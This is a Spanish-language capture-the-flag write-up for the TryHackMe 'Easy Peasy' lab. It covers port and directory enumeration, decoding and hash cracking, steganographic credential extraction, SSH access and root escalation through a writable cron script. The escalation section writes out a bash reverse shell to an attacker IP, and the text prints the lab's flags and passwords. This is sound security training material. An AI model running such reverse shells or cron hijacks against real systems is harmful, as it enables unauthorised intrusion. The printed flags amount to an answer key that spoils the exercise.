---
layout: writeup
title: Easy Peasy - TryHackMe
excerpt: "Para resolver Easy Peasy realizamos un reconocimiento inicial identificando servicios HTTP y SSH en puertos no convencionales. Durante la enumeración web se descubrieron múltiples rutas ocultas que contenían información codificada en diferentes formatos. Tras decodificarla y aplicar técnicas como esteganografía, se obtuvieron credenciales válidas para acceder por SSH. Finalmente, se escalaron privilegios aprovechando una tarea cron mal configurada que permitía ejecutar comandos como root."
date: 2026-04-08
classes: wide
header:
  teaser: /assets/images/thm-writeup-easypeasy/easypeasy_logo.png
  teaser_home_page: true
  icon: /assets/images/tryhackme.png
categories:
  - TryHackMe
tags:
  - Linux
  - Encoding
  - Steganography
  - Hash Cracking
  - SSH
  - Cron Jobs
---

![Logo Máquina Kenobi](/assets/images/thm-writeup-easypeasy/easypeasy_logo.png)

Para resolver Easy Peasy realizamos un reconocimiento inicial identificando servicios HTTP y SSH en puertos no convencionales. Durante la enumeración web se descubrieron múltiples rutas ocultas que contenían información codificada en diferentes formatos. Tras decodificarla y aplicar técnicas como ***esteganografía***, se obtuvieron credenciales válidas para acceder por SSH. Finalmente, se escalaron privilegios aprovechando una tarea `cron` mal configurada que permitía ejecutar comandos como `root`.

## Reconocimiento

Primero, realizamos un escaneo con Nmap para descubrir los puertos y servicios que están expuestos en la máquina.

```bash
nmap -p- --open -sVC --min-rate 5000 -n -Pn <IP victima>
```

![Escaneo puertos Nmap](/assets/images/thm-writeup-easypeasy/scanPorts.png)

Como podemos ver, nos ha reportado varios puertos abiertos: el puerto 80 servidor ***Nginx***, el puerto 6498 ***SSH*** y el puerto 65524 servidor ***Apache***.

## Enumeración

Una vez hemos comprobado qué puertos están abiertos y que se está ejecutando en ellos, vamos a indagar más.

Primero, está el puerto 80 servidor Nginx al que accederemos mediante el navegador. Nos muestra una página por defecto de Nginx.

```
http://<IP victima>/
```

![Acceso servidor Nginx](/assets/images/thm-writeup-easypeasy/accesoServerNginx.png)

Para descubrir más sobre el sitio web, vamos a hacer descubrimientos de directorios/archivos en el servidor. Para ello, utilizaremos la herramienta Gobuster que nos reportará que directorios válidos podemos acceder.

```bash
gobuster dir -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -u http://<IP victima>/ -x txt,php,html -t 100 -r
```

![Gobuster servidor Nginx 1](/assets/images/thm-writeup-easypeasy/gobusterNginx1.png)

Nos ha reportado tanto el archivo `robots.txt` (no contiene nada importante) como un directorio llamado `/hidden` al que si accedemos podemos ver una imagen de un lugar abandonado. 

![Directorio Hidden](/assets/images/thm-writeup-easypeasy/directorioHidden.png)

Vamos a seguir descubriendo más directorios/archivos ya que en este lugar no contiene nada más.

```bash
gobuster dir -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -u http://<IP victima>/hidden/ -x txt,php,html -t 100 -r
```

![Gobuster servidor Nginx 2](/assets/images/thm-writeup-easypeasy/gobusterNginx2.png)

Nos ha reportado un nuevo directorio llamado `/hidden/whatever` al que si accedemos podemos ver otra imagen de un paisaje.

```
http://<IP victima>/hidden/whatever
```

![Directorio Whatever](/assets/images/thm-writeup-easypeasy/directorioWhatever.png)

Si accedemos al código fuente de dicho sitio web, podemos ver una cadena codificado en `base64`.

```
ZmxhZ3tmMXJzN19mbDRnfQ==
```

![Cadena Base64](/assets/images/thm-writeup-easypeasy/cadenaBase64.png)

Para decodificarlo, vamos a utilizar la herramienta llamada `Cyberchef`, donde le proporcionamos la cadena y especificamos que es un `base64`. Como podemos ver, nos ha dado la primera flag que nos pide.

```
flag{f1rs7_fl4g}
```

![Cadena Decodificada](/assets/images/thm-writeup-easypeasy/cadenaDecodificada.png)

Después, el puerto 6498 SSH es un protocolo que nos permite entablar una conexión remota con la máquina víctima proporcionándonos una shell, pero no podemos acceder ya que necesitamos credenciales válidas.

Por último, el puerto 65524 servidor Apache al que accederemos mediante el navegador. Nos muestra una página por defecto de Apache.

```
http://<IP victima>:65524/
```

![Acceso servidor Apache](/assets/images/thm-writeup-easypeasy/accesoServerApache.png)

Para descubrir más sobre el sitio web, vamos a hacer descubrimientos de directorios/archivos en el servidor Apache. Para ello, utilizaremos la herramienta Gobuster que nos reportará que directorios válidos podemos acceder.

```bash
gobuster dir -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -u http://<IP victima>:65524/ -x txt,php,html -t 100 -r
```

![Gobuster servidor Apache](/assets/images/thm-writeup-easypeasy/gobusterApache.png)

Nos ha descubierto solo el archivo `/robots.txt`, al que si accedemos podemos ver que contiene una cadena hasheada en `MD5` y que es utilizado en la cabecera `User-Agent`.

```
http://<IP victima>:65524/robots.txt
```

![Robots Archivo Apache](/assets/images/thm-writeup-easypeasy/robotsArchivoApache.png)

Primero, intentamos descifrar el hash MD5 (`a18672860d0510e5ab6699730763b250`) mediante herramientas web, como `md5hashing.net`. Al descifrarlo, nos ha reportado la siguiente flag.

```
flag{1m_s3c0nd_fl4g}
```

![Hash MD5 Descifrado](/assets/images/thm-writeup-easypeasy/hashMD5Descifrado.png)

Solo nos queda un paso por comprobar, el hash MD5 se está utilizando en la cabecera `User-Agent`. Vamos a comprobar si al hacer una petición proporcionando dicho `User-Agent`, nos muestra otro contenido en la página.

```bash
curl -A a18672860d0510e5ab6699730763b250 http://<IP victima>:65524/
```

![Curl User Agent](/assets/images/thm-writeup-easypeasy/curlUserAgent.png)

Analizando la página, podemos ver que nos ha dado otra cadena codificada en el código.

```
ba....:ObsJmP173N2X6dOrAgEAL0Vu
```

![Hash Codigo Curl](/assets/images/thm-writeup-easypeasy/hashCodigoCurl.png)

Antes de seguir, si accedemos otra vez al servidor Apache, podemos ver que nos muestra otra de las flag que necesitamos en el contenido (`flag{9fdafbd64c47471a8f54cd3fc64cd312}`).

```
http://<IP victima>:65524/
```

![Flag Página Apache](/assets/images/thm-writeup-easypeasy/flagPaginaApache.png)

Ahora, vamos a intentar descifrar dicha cadena codificada con la herramienta `CyberChef`. Llegamos a la conclusión de que es una cadena codificada en `base62`, y al introducirla nos ha dado una posible ruta (`/n0th1ng3ls3m4tt3r`) para acceder en el sitio web.

```
https://gchq.github.io/CyberChef/
```

![CyberChef Hash Base62](/assets/images/thm-writeup-easypeasy/cyberchefHashBase62.png)

Al acceder a dicho directorio del sitio web, podemos ver que se trata de una página que en su contenido muestra tanto una imagen como otra cadena hasheada (`940d71e8655ac41efb5f8ab850668505b86dd64186a66e57d1483e7f5fe6fd81`).

```
http://<IP victima>:65524/n0th1ng3ls3m4tt3r
```

![Directorio n0th1ng3ls3m4tt3r Apache](/assets/images/thm-writeup-easypeasy/directorio_n0th1ng3ls3m4tt3r_Apache.png)

Vamos a descifrar dicha cadena. Para ello, vamos a guardar la cadena en un archivo llamado `hash`. 

```bash
nano hash
```

![Guardar Hash](/assets/images/thm-writeup-easypeasy/guardarHash.png)

Luego, vamos a identificar el algoritmo que se ha utilizado en dicha cadena con la herramienta `hashid`. Nos ha reportado varios algoritmos posibles, como `SHA-256, Haval-256, GOST`.

```bash
hashid hash
```

![Hashid Hash](/assets/images/thm-writeup-easypeasy/hashidHash.png)

Vamos a descifrar dicha cadena con el diccionario que nos han proporcionado (`easypeasy_1596838725703.txt`) y la herramienta `john-the-ripper`. Intentando descifrar la cadena con los algoritmos que nos proporcionó la herramienta anterior, nos ha dado resultado con el algoritmo `GOST` y nos reportó que la cadena descifrada es `mypasswordforthatjob`.

```bash
john -w=easypeasy_1596838725703.txt --format=gost hash
```

![Descifrar Hash](/assets/images/thm-writeup-easypeasy/descifrarHash.png)

Por último, vamos a obtener dicha imagen del directorio `/n0th1ng3ls3m4tt3r` para poder analizarla más tarde.

![Descarga Imagen Directorio](/assets/images/thm-writeup-easypeasy/descargaImagenDirectorio.png)

Una vez hemos obtenido dicha imagen, analizandola podemos recuperar un archivo dentro de la imagen, esta técnica se le llama ***Esteganografía*** (ocultar mensajes o información confidencial dentro de otros archivos). Utilizamos la siguiente herramienta llamada `steghide` para extraer dicho archivo dentro de la imagen y le proporcionamos el salvoconducta `mypasswordforthatjob` que hemos obtenido anteriormente.

```bash
steghide extract -sf binarycodepixabay.jpg
```

![Steghide Imagen](/assets/images/thm-writeup-easypeasy/steghideImagen.png)

Ahora, vamos mirar el contenido de dicho archivo extraido (`secrettext.txt`).

```bash
cat secrettext.txt
```

![Archivo Secret](/assets/images/thm-writeup-easypeasy/archivoSecret.png)

Como podemos ver, nos muestra el username `boring` y la password nos la muestra codificado en binario. Para ello, vamos a decodificarlo con la herramienta `CyberChef` dicho binario.

```
https://gchq.github.io/CyberChef/
```

![CyberChef Binario](/assets/images/thm-writeup-easypeasy/cyberchefBinario.png)

La herramienta `CyberChef` nos ha reportado la password del usuario `boring`. Ahora tenemos unas posibles credenciales para poder acceder a la máquina víctima: `boring:iconvertedmypasswordtobinary`.


## Explotación

Teniendo todos los datos que hemos enumerado en la fase anterior, vamos a acceder con las credenciales obtenidas (`boring:iconvertedmypasswordtobinary`) mediante el servicio SSH.

```bash
ssh boring@<IP victima>
```

![Boring SSH](/assets/images/thm-writeup-easypeasy/boringSSH.png)

Con esto hemos ganado acceso a la máquina víctima con el usuario `boring`, y podemos acceder a la flag de usuario que se encuentra en el directorio `boring/user.txt`.

```
synt{a0jvgf33zfa0ez4y}
```

![Flag Erronea Usuario](/assets/images/thm-writeup-easypeasy/flagErroneaUsuario.png)

Nos dice que esa es la flag pero los caracteres de la cadena están rotados. Esta técnica es un tipo de algoritmo de cifrado, el más conocido es el `ROT13`. Para ello, vamos a descifrarlo con la herramienta `CyberChef`.

```
https://gchq.github.io/CyberChef/
```

![CyberChef ROT13](/assets/images/thm-writeup-easypeasy/cyberchefROT13.png)

Con dicha herramienta nos ha devuelto la cadena correctamente, dandonos la flag de usuario (`flag{n0wits33msn0rm4l}`).

## Post-explotación

Ahora que tenemos acceso al equipo víctima, solo debemos de elevar nuestros privilegios al usuario `root`, ya que el usuario ***boring*** no tiene permisos.

Si analizamos la máquina, podemos ver que se ha creado una tarea del usuario `root` que ejecuta `cd /var/www/ && sudo bash .mysecretcronjob.sh` cada minuto.

```bash
cat /etc/crontab
```

![Archivo Crontab](/assets/images/thm-writeup-easypeasy/archivoCrontab.png)

Comprobamos dicho ejecutable que se encuentra en la ruta `/var/www/.mysecretcronjob.sh`. Como podemos ver, tenemos permisos en dicho ejecutable ya que el usuario `boring` es el propietario.

```bash
ls -la /var/www/
```

![Permisos Ejecutable](/assets/images/thm-writeup-easypeasy/permisosEjecutable.png)

Modificamos el ejecutable para que nos entable una reverse shell, mediante bash, hacia nuestra máquina atacante.

```bash
echo "bash -i >& /dev/tcp/192.168.128.181/4444 0>&1" > /var/www/.mysecretcronjob.sh

cat /var/www/.mysecretcronjob.sh
```

![Bash Reverse Shell](/assets/images/thm-writeup-easypeasy/bashReverseShell.png)

Ahora, nos ponemos en escucha en dicho puerto `4444` con la herramienta `netcat`. Esto nos entablará la reverse shell que hemos configurado y nos abrirá dicha shell con el usuario `root`.

```bash
rlwrap nc -lvnp 4444
```

![Netcat Reverse Shell](/assets/images/thm-writeup-easypeasy/netcatReverseShell.png)

Por último, podemos acceder a la flag de root (`flag{63a9f0ea7bb98050796b649e85481845}`) en el directorio `/root/.root.txt`.

```bash
ls -la /root

cat /root/.root.txt
```

![Flag Root](/assets/images/thm-writeup-easypeasy/FlagRoot.png)

## Conclusión

En esta máquina se identificaron varios servicios expuestos, destacando servidores web en puertos no convencionales y un servicio SSH. Durante la enumeración se descubrieron múltiples rutas ocultas que contenían información codificada en distintos formatos, lo que permitió obtener credenciales válidas mediante técnicas de decodificación y esteganografía.

Una vez dentro del sistema mediante SSH, se identificó una tarea `cron` ejecutada como `root` que apuntaba a un script modificable por el usuario, lo que permitió inyectar una reverse shell y escalar privilegios hasta `root`, logrando el control total de la máquina.